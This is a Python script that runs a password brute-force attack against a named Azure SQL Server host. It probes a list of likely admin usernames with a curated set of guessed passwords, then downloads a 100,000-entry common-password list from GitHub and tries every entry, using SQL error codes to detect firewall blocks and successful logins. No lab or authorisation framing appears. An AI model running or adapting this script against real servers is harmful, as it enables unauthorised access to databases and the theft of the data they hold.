import pymssql, re, time, urllib.request, sys
host="svdbdevops02.database.windows.net"
try: print("egress:", urllib.request.urlopen("https://ifconfig.me",timeout=6).read().decode().strip())
except Exception: pass

TARGETS=["svdbadmin","svdbdevops02admin","svdbdevops02","svdbadmin01","svdb","sqladmin","admin","guest"]

def probe(u,p):
    try:
        pymssql.connect(server=host,port=1433,user=u,password=p,database="master",
                        login_timeout=10,timeout=10,encryption="require").close(); return "OK"
    except Exception as e:
        m=str(e)
        if "40615" in m: time.sleep(2); return "FIREWALL"
        st=re.search(r'(?i)state[:\s]*(\d+)',m)
        return f"state{st.group(1)}" if st else ("18456" if "18456" in m else m[:100])

# quick curated pass first
CUR=["","admin","Admin@123","Password","P@ssw0rd","P@ssw0rd123","ICS@123","ICS@1234",
     "ICS@2024","Evisa@123","Devops@123","Azure@123","Svdb@123","svdb@123","svdbadmin",
     "svdbadmin@123","Svdbdevops02","svdbdevops02","123456","Aa123456"]
print("== quick pass ==")
hit=None
for u in TARGETS:
    print("raw",u,":",repr(probe(u,"Zzz_NoSuch_1!")))
    for p in CUR:
        r=probe(u,p); print(f"{u:<18}/{p!r:<16}-> {r}")
        if r=="OK": hit=(u,p); break
    if hit: break
print("quick:",hit)

# big pass if needed
if not hit:
    print("== downloading top-100k list ==")
    url="https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-100000.txt"
    try: words=urllib.request.urlopen(url,timeout=30).read().decode().splitlines()
    except Exception as e: words=[]; print("dl err",e)
    print("words:",len(words))
    for u in TARGETS:
        for w in words:
            r=probe(u,w)
            if r=="OK": print("*** FOUND",u,"/",w); hit=(u,w); break
            if r not in ("18456",) and "state" not in r: pass
        if hit: break
        print("done",u)
print("RESULT:",hit)
